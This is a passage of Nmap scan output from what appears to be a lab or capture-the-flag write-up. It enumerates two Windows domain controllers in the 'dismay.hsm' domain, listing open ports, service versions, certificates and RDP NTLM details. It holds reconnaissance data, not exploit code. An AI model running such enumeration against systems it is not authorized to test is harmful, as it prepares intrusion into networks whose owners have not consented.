3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
|_ssl-date: 2026-12-21T13:41:12+00:00; 0s from scanner time.
| ssl-cert: Subject: commonName=DC2.dismay.hsm
| Issuer: commonName=DC2.dismay.hsm
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-20T13:17:51
| Not valid after:  2027-06-21T13:17:51
| MD5:     c5b4 82ed fe2e ebc7 23b7 48c3 7204 c981
| SHA-1:   8217 526e 55c9 803b 32ff c750 c36e ec47 fe8b a7e0
| SHA-256: 0b17 4f57 c8d5 f124 5d8e d884 b79b 9bf6 4b5b 7ebd ccbf e179 8592 fd34 121f d519
| -----BEGIN CERTIFICATE-----
| MIIC4DCCAcigAwIBAgIQdZSHrwMlK6JH3h497Az/wzANBgkqhkiG9w0BAQsFADAZ
| MRcwFQYDVQQDEw5EQzIuZGlzbWF5LmhzbTAeFw0yNjEyMjAxMzE3NTFaFw0yNzA2
| MjExMzE3NTFaMBkxFzAVBgNVBAMTDkRDMi5kaXNtYXkuaHNtMIIBIjANBgkqhkiG
| 9w0BAQEFAAOCAQ8AMIIBCgKCAQEAy//cPPBmaMfh/v+FA1vGgqm+jZBGoOT9d4/g
| GrxEDUVRSnOhPjXkvuLNE2p9RhqtUMgbHxmVcLR2ejaQCbLFSfoKpfvr7p/yqtaE
| 8F6N4ZYRKEDaVsdKnhMs0BpFjpLNshxf5jvJb7dF30PodPEl30Nhxi7/nNsy0nWZ
| z5MpDtBejH6DR5OXRe5DmLX6pKlC37Uln1FFFHjw7eCdL8R1d8/SF5V6xnaDhjY4
| IV868xh0QiXpYH9vbhfJNdpOMi9QmU2nkqv0cbofIOi/XXM0G4xiGVxS0TGJfJfo
| v9byz1z65rDMGdhJpIVl7yc98YeIOUBlhOnPYJ4vpPmjO67ZAQIDAQABoyQwIjAT
| BgNVHSUEDDAKBggrBgEFBQcDATALBgNVHQ8EBAMCBDAwDQYJKoZIhvcNAQELBQAD
| ggEBADURK3qcbWOGMZkTxB1iAIbvaxQvOl4+dEx/wNRCzbj4oz0s8nDpvWaHM/UC
| 7Jqk2krXRiO5yZk1pJ1IIcpQnxr4zu8UDSCT+giA56XAtXW4TJANEbsANPDMVRy5
| JwAbSO8INQRltsF7HvXM+UDRGVa6ClffmWMRljJ9qybUfcGi+DB5/Ot46lQRmRDK
| 8V9Z1KkkpxLHK3sqQq430a4IAUqmHxrahExXx8y8tND8mvI+RPday9BhLaJ9pa4x
| IXUpmLBJJVpWnF021k9r52dRf4XNEbi6E8LjOXgMZPsgUP1+xDpqIbON9+3s2Q7B
| Zzm0BDPCwJENRmJ73Unz6cRR3Og=
|_-----END CERTIFICATE-----
| rdp-ntlm-info: 
|   Target_Name: DISMAY
|   NetBIOS_Domain_Name: DISMAY
|   NetBIOS_Computer_Name: DC2
|   DNS_Domain_Name: dismay.hsm
|   DNS_Computer_Name: DC2.dismay.hsm
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-21T13:40:31+00:00
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49675/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
49676/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49688/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
51056/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
53850/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
60908/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
OS fingerprint not ideal because: Missing a closed TCP port so results incomplete
No OS matches for host
TCP/IP fingerprint:
SCAN(V=7.99%E=4%D=12/21%OT=53%CT=%CU=%PV=Y%DS=3%DC=T%G=N%TM=6B292C7C%P=x86_64-pc-linux-gnu)
SEQ(SP=100%GCD=1%ISR=110%TI=I%TS=A)
SEQ(SP=104%GCD=1%ISR=10A%TI=I%TS=A)
OPS(O1=M510NW8ST11%O2=M510NW8ST11%O3=M510NW8NNT11%O4=M510NW8ST11%O5=M510NW8ST11%O6=M510ST11)
WIN(W1=FFFF%W2=FFFF%W3=FFFF%W4=FFFF%W5=FFFF%W6=FFDC)
ECN(R=Y%DF=Y%TG=80%W=FFFF%O=M510NW8NNS%CC=Y%Q=)
T1(R=Y%DF=Y%TG=80%S=O%A=S+%F=AS%RD=0%Q=)
T2(R=N)
T3(R=N)
T4(R=N)
U1(R=N)
IE(R=N)

Uptime guess: 0.016 days (since Mon Dec 21 13:17:33 2026)
Network Distance: 3 hops
TCP Sequence Prediction: Difficulty=256 (Good luck!)
IP ID Sequence Generation: Incremental
Service Info: Host: DC2; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time: 
|   date: 2026-12-21T13:40:35
|_  start_date: N/A
|_clock-skew: mean: 1s, deviation: 1s, median: 2s
| p2p-conficker: 
|   Checking for Conficker.C or higher...
|   Check 1 (port 28490/tcp): CLEAN (Timeout)
|   Check 2 (port 45881/tcp): CLEAN (Timeout)
|   Check 3 (port 24971/udp): CLEAN (Timeout)
|   Check 4 (port 38056/udp): CLEAN (Timeout)
|_  0/4 checks are positive: Host is CLEAN or ports are blocked
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

TRACEROUTE (using port 445/tcp)
HOP RTT       ADDRESS
1   188.23 ms 10.200.0.1
2   ...
3   192.39 ms 10.1.129.178

Read data files from: /usr/share/nmap
OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Mon Dec 21 13:41:16 2026 -- 1 IP address (1 host up) scanned in 123.66 seconds

```

### 10.1.169.157 Nmap scan. (DC1)

```
# Nmap 7.99 scan initiated Mon Dec 21 13:39:36 2026 as: /usr/lib/nmap/nmap -vvv -p 53,88,135,139,389,445,464,593,636,3269,3268,3389,5985,9389,49664,49669,49840,49841,49853,49867,49879 -sV -v -A -Pn -oN nmap.txt 10.1.169.157
Nmap scan report for 10.1.169.157
Host is up, received user-set (0.19s latency).
Scanned at 2026-12-21 13:39:37 UTC for 113s

PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-21 13:39:44Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: dismay.hsm, Site: Default-First-Site-Name)
|_ssl-date: 2026-12-21T13:41:29+00:00; +2s from scanner time.
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC1.dismay.hsm, DNS:dismay.hsm, DNS:DISMAY
| Issuer: commonName=dismay-DC2-CA/domainComponent=dismay
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-12-12T13:42:13
| Not valid after:  2026-12-12T13:42:13
| MD5:     c7f1 e8e6 5284 5c2b 6c7d 6126 acfb 62df
| SHA-1:   8f8d 0940 0326 01cc 6421 b23f fb6c 8108 a319 cb0e
| SHA-256: ce11 0249 bb36 4c9f cf23 1eaa 9fce d6e7 5bdd bb13 e72b b59e 166e 4a06 ba00 dc40
| -----BEGIN CERTIFICATE-----
| MIIF4zCCBMugAwIBAgITMgAAAAkoUcPxf8CmhQAAAAAACTANBgkqhkiG9w0BAQsF
| ADBFMRMwEQYKCZImiZPyLGQBGRYDaHNtMRYwFAYKCZImiZPyLGQBGRYGZGlzbWF5
| MRYwFAYDVQQDEw1kaXNtYXktREMyLUNBMB4XDTI1MTIxMjEzNDIxM1oXDTI2MTIx
| MjEzNDIxM1owADCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBANKR450o
| hnPc7gPFWT8dGr6Bv6rK6ICg/pR5WVtQIYNHzgSxcRUDG4ipLhiNq/TjmhaSzm+9
| Oe0GlY8xkbDcA69jF4umwgEi/4Zx8oc7kjlM4MA9Il9StX48PfpO/sEXqVNAlnwa
| V3TGaPlKE7CGU1J2tRA24flI0nXNsLcHseOFvh11MkD5RBmgS75wIt5bAc172bOf
| gStlx8YUh17lYAV4+vgliAgEp3Lv2QO3BOAnMOQ3CJwpSOeu0zX7cwqlABpksavG
| bPVdW4zibWOuM/rCsNatye4H3p7Om9VelpwKLiaUEaHl6oncR5+nsODw3HJsJKwR
| ZY8eERyIw7o/nEUCAwEAAaOCAw8wggMLMDYGCSsGAQQBgjcVBwQpMCcGHysGAQQB
| gjcVCIaL0m2Ci5EUh92XI52yC6bSAYFiASECAW4CAQAwMgYDVR0lBCswKQYIKwYB
| BQUHAwIGCCsGAQUFBwMBBgorBgEEAYI3FAICBgcrBgEFAgMFMA4GA1UdDwEB/wQE
| AwIFoDBABgkrBgEEAYI3FQoEMzAxMAoGCCsGAQUFBwMCMAoGCCsGAQUFBwMBMAwG
| CisGAQQBgjcUAgIwCQYHKwYBBQIDBTAdBgNVHQ4EFgQUoJhQeVb4nomOQdJOr+04
| eKrv0EowHwYDVR0jBBgwFoAUcjsiP0AlkITf7wMtDk41epYddmkwgcYGA1UdHwSB
| vjCBuzCBuKCBtaCBsoaBr2xkYXA6Ly8vQ049ZGlzbWF5LURDMi1DQSxDTj1EQzIs
| Q049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENO
| PUNvbmZpZ3VyYXRpb24sREM9ZGlzbWF5LERDPWhzbT9jZXJ0aWZpY2F0ZVJldm9j
| YXRpb25MaXN0P2Jhc2U/b2JqZWN0Q2xhc3M9Y1JMRGlzdHJpYnV0aW9uUG9pbnQw
| gb4GCCsGAQUFBwEBBIGxMIGuMIGrBggrBgEFBQcwAoaBnmxkYXA6Ly8vQ049ZGlz
| bWF5LURDMi1DQSxDTj1BSUEsQ049UHVibGljJTIwS2V5JTIwU2VydmljZXMsQ049
| U2VydmljZXMsQ049Q29uZmlndXJhdGlvbixEQz1kaXNtYXksREM9aHNtP2NBQ2Vy
| dGlmaWNhdGU/YmFzZT9vYmplY3RDbGFzcz1jZXJ0aWZpY2F0aW9uQXV0aG9yaXR5
| MDAGA1UdEQEB/wQmMCSCDkRDMS5kaXNtYXkuaHNtggpkaXNtYXkuaHNtggZESVNN
| QVkwTwYJKwYBBAGCNxkCBEIwQKA+BgorBgEEAYI3GQIBoDAELlMtMS01LTIxLTEz
| NTk1MDE5NjItNDA2NDYzNDg0MS0zNTU4NTU5NzMxLTEwMDAwDQYJKoZIhvcNAQEL
| BQADggEBAFBWG66aJPUXzRSHju8L+KepPbQIjl7Ga7yrVvxdopUgXa3ZBBrZqBHv
| /4Th1Ivb7jOMWFcuqibcnGdljAfmLkHHA2W0VKLDdIFlTc2DsifYNLbnPtfkr1Kd
| mLOYvF2UQJrCHKJqgaQyGSJqVahyiyHEf31AHSuy39syyWJ8X4OnPrWw1qZYRW/7
| xdtkp00EH4kkjVTmWpWHUmGyeeTbxjtDnhFNs+AQ3KXtVb5YKeZi+4F/L9tAs9rk
| kr00NA7DLSDK49uqcQATzziTtTr1+/OqSJew7iv54BTIiF2UtAAz8MYJ9c9PqLoU
| ERWYbfhKq11w2cc5m8iqzNsSaM2aZv0=
|_-----END CERTIFICATE-----
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: dismay.hsm, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC1.dismay.hsm, DNS:dismay.hsm, DNS:DISMAY
| Issuer: commonName=dismay-DC2-CA/domainComponent=dismay
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-12-12T13:42:13
| Not valid after:  2026-12-12T13:42:13
| MD5:     c7f1 e8e6 5284 5c2b 6c7d 6126 acfb 62df
| SHA-1:   8f8d 0940 0326 01cc 6421 b23f fb6c 8108 a319 cb0e
| SHA-256: ce11 0249 bb36 4c9f cf23 1eaa 9fce d6e7 5bdd bb13 e72b b59e 166e 4a06 ba00 dc40
| -----BEGIN CERTIFICATE-----
| MIIF4zCCBMugAwIBAgITMgAAAAkoUcPxf8CmhQAAAAAACTANBgkqhkiG9w0BAQsF
| ADBFMRMwEQYKCZImiZPyLGQBGRYDaHNtMRYwFAYKCZImiZPyLGQBGRYGZGlzbWF5
| MRYwFAYDVQQDEw1kaXNtYXktREMyLUNBMB4XDTI1MTIxMjEzNDIxM1oXDTI2MTIx
| MjEzNDIxM1owADCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBANKR450o
| hnPc7gPFWT8dGr6Bv6rK6ICg/pR5WVtQIYNHzgSxcRUDG4ipLhiNq/TjmhaSzm+9
| Oe0GlY8xkbDcA69jF4umwgEi/4Zx8oc7kjlM4MA9Il9StX48PfpO/sEXqVNAlnwa
| V3TGaPlKE7CGU1J2tRA24flI0nXNsLcHseOFvh11MkD5RBmgS75wIt5bAc172bOf
| gStlx8YUh17lYAV4+vgliAgEp3Lv2QO3BOAnMOQ3CJwpSOeu0zX7cwqlABpksavG
| bPVdW4zibWOuM/rCsNatye4H3p7Om9VelpwKLiaUEaHl6oncR5+nsODw3HJsJKwR
| ZY8eERyIw7o/nEUCAwEAAaOCAw8wggMLMDYGCSsGAQQBgjcVBwQpMCcGHysGAQQB
| gjcVCIaL0m2Ci5EUh92XI52yC6bSAYFiASECAW4CAQAwMgYDVR0lBCswKQYIKwYB
| BQUHAwIGCCsGAQUFBwMBBgorBgEEAYI3FAICBgcrBgEFAgMFMA4GA1UdDwEB/wQE
| AwIFoDBABgkrBgEEAYI3FQoEMzAxMAoGCCsGAQUFBwMCMAoGCCsGAQUFBwMBMAwG
| CisGAQQBgjcUAgIwCQYHKwYBBQIDBTAdBgNVHQ4EFgQUoJhQeVb4nomOQdJOr+04
| eKrv0EowHwYDVR0jBBgwFoAUcjsiP0AlkITf7wMtDk41epYddmkwgcYGA1UdHwSB
| vjCBuzCBuKCBtaCBsoaBr2xkYXA6Ly8vQ049ZGlzbWF5LURDMi1DQSxDTj1EQzIs
| Q049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENO
| PUNvbmZpZ3VyYXRpb24sREM9ZGlzbWF5LERDPWhzbT9jZXJ0aWZpY2F0ZVJldm9j
| YXRpb25MaXN0P2Jhc2U/b2JqZWN0Q2xhc3M9Y1JMRGlzdHJpYnV0aW9uUG9pbnQw
| gb4GCCsGAQUFBwEBBIGxMIGuMIGrBggrBgEFBQcwAoaBnmxkYXA6Ly8vQ049ZGlz
| bWF5LURDMi1DQSxDTj1BSUEsQ049UHVibGljJTIwS2V5JTIwU2VydmljZXMsQ049
| U2VydmljZXMsQ049Q29uZmlndXJhdGlvbixEQz1kaXNtYXksREM9aHNtP2NBQ2Vy
| dGlmaWNhdGU/YmFzZT9vYmplY3RDbGFzcz1jZXJ0aWZpY2F0aW9uQXV0aG9yaXR5
| MDAGA1UdEQEB/wQmMCSCDkRDMS5kaXNtYXkuaHNtggpkaXNtYXkuaHNtggZESVNN
| QVkwTwYJKwYBBAGCNxkCBEIwQKA+BgorBgEEAYI3GQIBoDAELlMtMS01LTIxLTEz
| NTk1MDE5NjItNDA2NDYzNDg0MS0zNTU4NTU5NzMxLTEwMDAwDQYJKoZIhvcNAQEL
| BQADggEBAFBWG66aJPUXzRSHju8L+KepPbQIjl7Ga7yrVvxdopUgXa3ZBBrZqBHv
| /4Th1Ivb7jOMWFcuqibcnGdljAfmLkHHA2W0VKLDdIFlTc2DsifYNLbnPtfkr1Kd
| mLOYvF2UQJrCHKJqgaQyGSJqVahyiyHEf31AHSuy39syyWJ8X4OnPrWw1qZYRW/7
| xdtkp00EH4kkjVTmWpWHUmGyeeTbxjtDnhFNs+AQ3KXtVb5YKeZi+4F/L9tAs9rk
| kr00NA7DLSDK49uqcQATzziTtTr1+/OqSJew7iv54BTIiF2UtAAz8MYJ9c9PqLoU
| ERWYbfhKq11w2cc5m8iqzNsSaM2aZv0=
|_-----END CERTIFICATE-----
|_ssl-date: 2026-12-21T13:41:28+00:00; +1s from scanner time.
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: dismay.hsm, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC1.dismay.hsm, DNS:dismay.hsm, DNS:DISMAY
| Issuer: commonName=dismay-DC2-CA/domainComponent=dismay
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-12-12T13:42:13
| Not valid after:  2026-12-12T13:42:13
| MD5:     c7f1 e8e6 5284 5c2b 6c7d 6126 acfb 62df
| SHA-1:   8f8d 0940 0326 01cc 6421 b23f fb6c 8108 a319 cb0e
| SHA-256: ce11 0249 bb36 4c9f cf23 1eaa 9fce d6e7 5bdd bb13 e72b b59e 166e 4a06 ba00 dc40
| -----BEGIN CERTIFICATE-----
| MIIF4zCCBMugAwIBAgITMgAAAAkoUcPxf8CmhQAAAAAACTANBgkqhkiG9w0BAQsF
| ADBFMRMwEQYKCZImiZPyLGQBGRYDaHNtMRYwFAYKCZImiZPyLGQBGRYGZGlzbWF5
| MRYwFAYDVQQDEw1kaXNtYXktREMyLUNBMB4XDTI1MTIxMjEzNDIxM1oXDTI2MTIx
| MjEzNDIxM1owADCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBANKR450o
| hnPc7gPFWT8dGr6Bv6rK6ICg/pR5WVtQIYNHzgSxcRUDG4ipLhiNq/TjmhaSzm+9
| Oe0GlY8xkbDcA69jF4umwgEi/4Zx8oc7kjlM4MA9Il9StX48PfpO/sEXqVNAlnwa
| V3TGaPlKE7CGU1J2tRA24flI0nXNsLcHseOFvh11MkD5RBmgS75wIt5bAc172bOf
| gStlx8YUh17lYAV4+vgliAgEp3Lv2QO3BOAnMOQ3CJwpSOeu0zX7cwqlABpksavG
| bPVdW4zibWOuM/rCsNatye4H3p7Om9VelpwKLiaUEaHl6oncR5+nsODw3HJsJKwR
| ZY8eERyIw7o/nEUCAwEAAaOCAw8wggMLMDYGCSsGAQQBgjcVBwQpMCcGHysGAQQB
| gjcVCIaL0m2Ci5EUh92XI52yC6bSAYFiASECAW4CAQAwMgYDVR0lBCswKQYIKwYB
| BQUHAwIGCCsGAQUFBwMBBgorBgEEAYI3FAICBgcrBgEFAgMFMA4GA1UdDwEB/wQE
| AwIFoDBABgkrBgEEAYI3FQoEMzAxMAoGCCsGAQUFBwMCMAoGCCsGAQUFBwMBMAwG
| CisGAQQBgjcUAgIwCQYHKwYBBQIDBTAdBgNVHQ4EFgQUoJhQeVb4nomOQdJOr+04
| eKrv0EowHwYDVR0jBBgwFoAUcjsiP0AlkITf7wMtDk41epYddmkwgcYGA1UdHwSB
| vjCBuzCBuKCBtaCBsoaBr2xkYXA6Ly8vQ049ZGlzbWF5LURDMi1DQSxDTj1EQzIs
| Q049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENO
| PUNvbmZpZ3VyYXRpb24sREM9ZGlzbWF5LERDPWhzbT9jZXJ0aWZpY2F0ZVJldm9j
| YXRpb25MaXN0P2Jhc2U/b2JqZWN0Q2xhc3M9Y1JMRGlzdHJpYnV0aW9uUG9pbnQw
| gb4GCCsGAQUFBwEBBIGxMIGuMIGrBggrBgEFBQcwAoaBnmxkYXA6Ly8vQ049ZGlz
| bWF5LURDMi1DQSxDTj1BSUEsQ049UHVibGljJTIwS2V5JTIwU2VydmljZXMsQ049
| U2VydmljZXMsQ049Q29uZmlndXJhdGlvbixEQz1kaXNtYXksREM9aHNtP2NBQ2Vy
| dGlmaWNhdGU/YmFzZT9vYmplY3RDbGFzcz1jZXJ0aWZpY2F0aW9uQXV0aG9yaXR5
| MDAGA1UdEQEB/wQmMCSCDkRDMS5kaXNtYXkuaHNtggpkaXNtYXkuaHNtggZESVNN
| QVkwTwYJKwYBBAGCNxkCBEIwQKA+BgorBgEEAYI3GQIBoDAELlMtMS01LTIxLTEz
| NTk1MDE5NjItNDA2NDYzNDg0MS0zNTU4NTU5NzMxLTEwMDAwDQYJKoZIhvcNAQEL
| BQADggEBAFBWG66aJPUXzRSHju8L+KepPbQIjl7Ga7yrVvxdopUgXa3ZBBrZqBHv
| /4Th1Ivb7jOMWFcuqibcnGdljAfmLkHHA2W0VKLDdIFlTc2DsifYNLbnPtfkr1Kd
| mLOYvF2UQJrCHKJqgaQyGSJqVahyiyHEf31AHSuy39syyWJ8X4OnPrWw1qZYRW/7
| xdtkp00EH4kkjVTmWpWHUmGyeeTbxjtDnhFNs+AQ3KXtVb5YKeZi+4F/L9tAs9rk
| kr00NA7DLSDK49uqcQATzziTtTr1+/OqSJew7iv54BTIiF2UtAAz8MYJ9c9PqLoU
| ERWYbfhKq11w2cc5m8iqzNsSaM2aZv0=
|_-----END CERTIFICATE-----
|_ssl-date: 2026-12-21T13:41:29+00:00; +2s from scanner time.
3269/tcp  open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: dismay.hsm, Site: Default-First-Site-Name)
| ssl-cert: Subject: 
| Subject Alternative Name: DNS:DC1.dismay.hsm, DNS:dismay.hsm, DNS:DISMAY
| Issuer: commonName=dismay-DC2-CA/domainComponent=dismay
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2025-12-12T13:42:13
| Not valid after:  2026-12-12T13:42:13
| MD5:     c7f1 e8e6 5284 5c2b 6c7d 6126 acfb 62df
| SHA-1:   8f8d 0940 0326 01cc 6421 b23f fb6c 8108 a319 cb0e
| SHA-256: ce11 0249 bb36 4c9f cf23 1eaa 9fce d6e7 5bdd bb13 e72b b59e 166e 4a06 ba00 dc40
| -----BEGIN CERTIFICATE-----
| MIIF4zCCBMugAwIBAgITMgAAAAkoUcPxf8CmhQAAAAAACTANBgkqhkiG9w0BAQsF
| ADBFMRMwEQYKCZImiZPyLGQBGRYDaHNtMRYwFAYKCZImiZPyLGQBGRYGZGlzbWF5
| MRYwFAYDVQQDEw1kaXNtYXktREMyLUNBMB4XDTI1MTIxMjEzNDIxM1oXDTI2MTIx
| MjEzNDIxM1owADCCASIwDQYJKoZIhvcNAQEBBQADggEPADCCAQoCggEBANKR450o
| hnPc7gPFWT8dGr6Bv6rK6ICg/pR5WVtQIYNHzgSxcRUDG4ipLhiNq/TjmhaSzm+9
| Oe0GlY8xkbDcA69jF4umwgEi/4Zx8oc7kjlM4MA9Il9StX48PfpO/sEXqVNAlnwa
| V3TGaPlKE7CGU1J2tRA24flI0nXNsLcHseOFvh11MkD5RBmgS75wIt5bAc172bOf
| gStlx8YUh17lYAV4+vgliAgEp3Lv2QO3BOAnMOQ3CJwpSOeu0zX7cwqlABpksavG
| bPVdW4zibWOuM/rCsNatye4H3p7Om9VelpwKLiaUEaHl6oncR5+nsODw3HJsJKwR
| ZY8eERyIw7o/nEUCAwEAAaOCAw8wggMLMDYGCSsGAQQBgjcVBwQpMCcGHysGAQQB
| gjcVCIaL0m2Ci5EUh92XI52yC6bSAYFiASECAW4CAQAwMgYDVR0lBCswKQYIKwYB
| BQUHAwIGCCsGAQUFBwMBBgorBgEEAYI3FAICBgcrBgEFAgMFMA4GA1UdDwEB/wQE
| AwIFoDBABgkrBgEEAYI3FQoEMzAxMAoGCCsGAQUFBwMCMAoGCCsGAQUFBwMBMAwG
| CisGAQQBgjcUAgIwCQYHKwYBBQIDBTAdBgNVHQ4EFgQUoJhQeVb4nomOQdJOr+04
| eKrv0EowHwYDVR0jBBgwFoAUcjsiP0AlkITf7wMtDk41epYddmkwgcYGA1UdHwSB
| vjCBuzCBuKCBtaCBsoaBr2xkYXA6Ly8vQ049ZGlzbWF5LURDMi1DQSxDTj1EQzIs
| Q049Q0RQLENOPVB1YmxpYyUyMEtleSUyMFNlcnZpY2VzLENOPVNlcnZpY2VzLENO
| PUNvbmZpZ3VyYXRpb24sREM9ZGlzbWF5LERDPWhzbT9jZXJ0aWZpY2F0ZVJldm9j
| YXRpb25MaXN0P2Jhc2U/b2JqZWN0Q2xhc3M9Y1JMRGlzdHJpYnV0aW9uUG9pbnQw
| gb4GCCsGAQUFBwEBBIGxMIGuMIGrBggrBgEFBQcwAoaBnmxkYXA6Ly8vQ049ZGlz
| bWF5LURDMi1DQSxDTj1BSUEsQ049UHVibGljJTIwS2V5JTIwU2VydmljZXMsQ049
| U2VydmljZXMsQ049Q29uZmlndXJhdGlvbixEQz1kaXNtYXksREM9aHNtP2NBQ2Vy
| dGlmaWNhdGU/YmFzZT9vYmplY3RDbGFzcz1jZXJ0aWZpY2F0aW9uQXV0aG9yaXR5
| MDAGA1UdEQEB/wQmMCSCDkRDMS5kaXNtYXkuaHNtggpkaXNtYXkuaHNtggZESVNN
| QVkwTwYJKwYBBAGCNxkCBEIwQKA+BgorBgEEAYI3GQIBoDAELlMtMS01LTIxLTEz
| NTk1MDE5NjItNDA2NDYzNDg0MS0zNTU4NTU5NzMxLTEwMDAwDQYJKoZIhvcNAQEL
| BQADggEBAFBWG66aJPUXzRSHju8L+KepPbQIjl7Ga7yrVvxdopUgXa3ZBBrZqBHv
| /4Th1Ivb7jOMWFcuqibcnGdljAfmLkHHA2W0VKLDdIFlTc2DsifYNLbnPtfkr1Kd
| mLOYvF2UQJrCHKJqgaQyGSJqVahyiyHEf31AHSuy39syyWJ8X4OnPrWw1qZYRW/7
| xdtkp00EH4kkjVTmWpWHUmGyeeTbxjtDnhFNs+AQ3KXtVb5YKeZi+4F/L9tAs9rk
| kr00NA7DLSDK49uqcQATzziTtTr1+/OqSJew7iv54BTIiF2UtAAz8MYJ9c9PqLoU
| ERWYbfhKq11w2cc5m8iqzNsSaM2aZv0=
|_-----END CERTIFICATE-----
|_ssl-date: 2026-12-21T13:41:28+00:00; +1s from scanner time.
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
| ssl-cert: Subject: commonName=DC1.dismay.hsm
| Issuer: commonName=DC1.dismay.hsm
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-20T13:17:52
| Not valid after:  2027-06-21T13:17:52
| MD5:     8ec9 5866 d417 89ed 949b c6cf 0ea2 162a
| SHA-1:   1244 cc65 bfef 53d2 8ddc 71e8 a38c 60fb 8a2b 623b
| SHA-256: 82de b38d f59e 9e45 6474 d940 0923 a202 72b6 b879 942c c356 a96f 09b5 7379 16a7
| -----BEGIN CERTIFICATE-----
| MIIC4DCCAcigAwIBAgIQfeWJnVL6Z4RK4mLApBDIVzANBgkqhkiG9w0BAQsFADAZ
| MRcwFQYDVQQDEw5EQzEuZGlzbWF5LmhzbTAeFw0yNjEyMjAxMzE3NTJaFw0yNzA2
| MjExMzE3NTJaMBkxFzAVBgNVBAMTDkRDMS5kaXNtYXkuaHNtMIIBIjANBgkqhkiG
| 9w0BAQEFAAOCAQ8AMIIBCgKCAQEAsKN2BmuA+g/UyvPN0prqwT1fo4JJgtsNpMOT
| Bqj80aNKQHAZ/AD+QIhvTi+u08FlMaz0vLOsaUwhL3tDs4bZpVKkU4RGPPdwWRA4
| SyCXS8EywqR6/5/nUAZ2MiqfLnkfp6uUlMnOjkBbxq/zlylpWGDk6K+nwQ+gAg+B
| MECflXuT5Rn/MDlGO1QPfbqOhO4wVsQPp2YID0sXZlkjVRtATqXdpwBzysBI/uBx
| TBWcF6xA63wCoj4nEBrPiBRMWbuBp8ker562PQKLmm8dPuivcY7O7qwksNYs7ozt
| k6Z2Tip0teY1+YBUU3RrScEFj+BgWlJ6IH+Y0RjjIzWwek5+VQIDAQABoyQwIjAT
| BgNVHSUEDDAKBggrBgEFBQcDATALBgNVHQ8EBAMCBDAwDQYJKoZIhvcNAQELBQAD
| ggEBAEpmRHznKlGquqaxow7C98Xmpr37hvrmWVFKdKOpkoguf/B7wW0b4kHRILEy
| xCAUU4Ol8FAHtvZciGUkKL+Z0RsqGhtGLkKNFWJwumZ7xGL8p2ITzskZzK5JZHOG
| o2Z2iyzwRgywIBKzWS5XWUn/ySXPDZsJMv2OX5JrYPcsmDLnbZ+jAIRAiLerbyNj
| toFGaPNKm84eDDrL/5xeHZbaRGzHmPep/GVIp4AMOAN1j17vKDBAcfZwWPbBh5HW
| dcNCnf1Hxo/hpOqV46o8yHp6tPFAPq8vCWPuTOwd+0tBa7Fruc64SbJyW+CmPSCH
| nDK0zwz6V/xBGP7R4yMUWyLky+U=
|_-----END CERTIFICATE-----
| rdp-ntlm-info: 
|   Target_Name: DISMAY
|   NetBIOS_Domain_Name: DISMAY
|   NetBIOS_Computer_Name: DC1
|   DNS_Domain_Name: dismay.hsm
|   DNS_Computer_Name: DC1.dismay.hsm
|   DNS_Tree_Name: dismay.hsm
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-21T13:40:49+00:00
